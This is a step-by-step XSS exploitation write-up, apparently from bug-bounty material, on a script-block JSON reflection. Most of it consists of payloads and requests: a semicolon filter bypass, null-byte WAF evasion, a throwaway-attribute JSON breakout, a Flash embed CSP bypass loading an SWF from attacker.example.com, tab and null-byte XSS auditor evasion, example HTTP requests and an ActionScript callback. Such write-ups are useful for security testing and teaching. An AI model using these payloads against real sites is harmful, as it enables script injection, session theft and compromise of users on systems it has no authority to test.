# XSS via Multi-Layer Bypass Chain: JSON Encoding Breakout, Null-Byte WAF Evasion, CSP via Flash Embed, and XSS Auditor Bypass

## Overview

User input reflected inside `<script>` block — multiple independent defences (XSS filter, WAF, JSON encoding, CSP, browser XSS auditor) each defeated individually and chained. Key techniques: semicolon-prefix filter bypass, null-byte WAF evasion, throwaway-attribute JSON encoding breakout, `<embed>`-based CSP bypass using Flash SWF w/ `allowscriptaccess='always'`, null-byte/tab-character XSS auditor confusion.

## Indicators of Vulnerability

- User input reflected inside `<script>` block in JSON structure (e.g., `var data = {"key": "USER_INPUT"}`)
- App XSS filter strips HTML tags but bypassed by prepending `;`
- WAF blocks common XSS patterns but doesn't normalize null bytes
- CSP permits `https:` or broad wildcard for `object-src`/`script-src`
- Same input processing shared across multiple endpoints — JSON encoding flaw systemic

## Exploitation Methodology

1. **Locate reflection inside `<script>` block.** Submit canary, inspect for `{"key":"CANARY"}`.

2. **Bypass XSS filter with semicolon prefix.**

   ```
   # Without: filter strips </script><u>test
   # With:    ;</script><u>test passes intact
   ```

3. **Bypass WAF with null-byte insertion.** `%00` within blocked tokens — WAF sees modified string; app strips null bytes; browser sees clean HTML.

   ```
   # <sc%00ript> → WAF sees "sc\x00ript"; app strips; browser sees <script>
   # alert/**/(1) — comment obfuscates function-call pattern
   ```

4. **Break JSON encoding with throwaway attribute.** JSON encoding converts first `=` → `:`, breaking attr syntax. Sacrificial first attribute absorbs transformation.

   ```
   # Without throwaway: embed/sr%00c='...' → embed/sr%00c:'...' (broken)
   # With throwaway:    embed/test='asdf'/sr%00c='...' → embed/test:'asdf'/src='...' (intact)
   ;</script><embed/test='asdf'/sr%00c='//attacker.example.com/xss.swf'>
   ```

5. **Bypass CSP via `<embed>` with Flash SWF.** If `object-src` permits `https:`, load external SWF w/ `allowscriptaccess='always'`. SWF calls back via `ExternalInterface`:

   ```actionscript
   ExternalInterface.call("0);}catch(e){};alert(document.domain);//");
   ```

 Full embed payload:
   ```
   ;</script><embed/test='asdf'/sr%00c='//attacker.example.com/xss.swf'/allow%00scriptaccess='always'>
   ```

6. **Evade browser XSS auditor with null-bytes and tab chars (`%09`).**

   ```
   </script><em;<;>;<embed /test=''/+allowscript%00acces%00s='al%00%09ways'+%09%00s%09r%00c='//attacker.example.com/xss2.swf'><em;
   ```

## Example Requests and Responses

```
# Step 2 — filter bypass confirmation
GET /embeddable/listing_frame?id=12345&city-link-index=;</script><u>test HTTP/1.1
```

```
HTTP/1.1 200 OK
<script>
  var pageData = {"cityLinkIndex":";</script>
</script>
<u>test   <!-- <u> survives -->
```

```
# Step 5 — full CSP bypass via Flash embed
Content-Security-Policy: script-src 'self' https:; object-src https:
<embed test:'asdf' src='//attacker.example.com/xss.swf' allowscriptaccess='always'>
```

## Validation

**CONFIRM** — Submit `;</script><u>CANARY</u>`. If `<u>CANARY</u>` renders in DOM, breakout confirmed.

**EXPLOIT** — Chain full sequence; confirm `alert(document.domain)` fires.

**POC:**
```
# 1. Host xss.swf: ExternalInterface.call("0);}catch(e){};alert(document.domain);//");
# 2. Deliver URL with XSS auditor evasion payload
# 3. Probe additional endpoints for same JSON encoding flaw
```

```bash
# Recon checklist
# Look for user input reflected inside <script> tags with JSON encoding
# Test semicolons, null-bytes (%00), tabs (%09) against WAFs
# Check CSP headers for object-src https: (exploitable with Flash)
# Test if same encoding flaw exists across multiple endpoints
```

Severity: **P2** (stored) / **P3** (reflected).

## Key Takeaways

- Semicolon prefix (`;`) bypasses XSS filters matching tag patterns at start of injected string.
- Null-byte (`%00`): WAF sees non-matching string; app strips; browser sees clean HTML.
- Throwaway-attribute: absorbs JSON `=`→`:` artefact with sacrificial attribute — broadly reusable.
- Flash `ExternalInterface`-based CSP bypass largely obsolete (Flash EOL); underlying principle — JSONP/`<object>` as alternatives — remains current.
- JSON encoding flaw in one endpoint almost always systemic — audit all siblings.
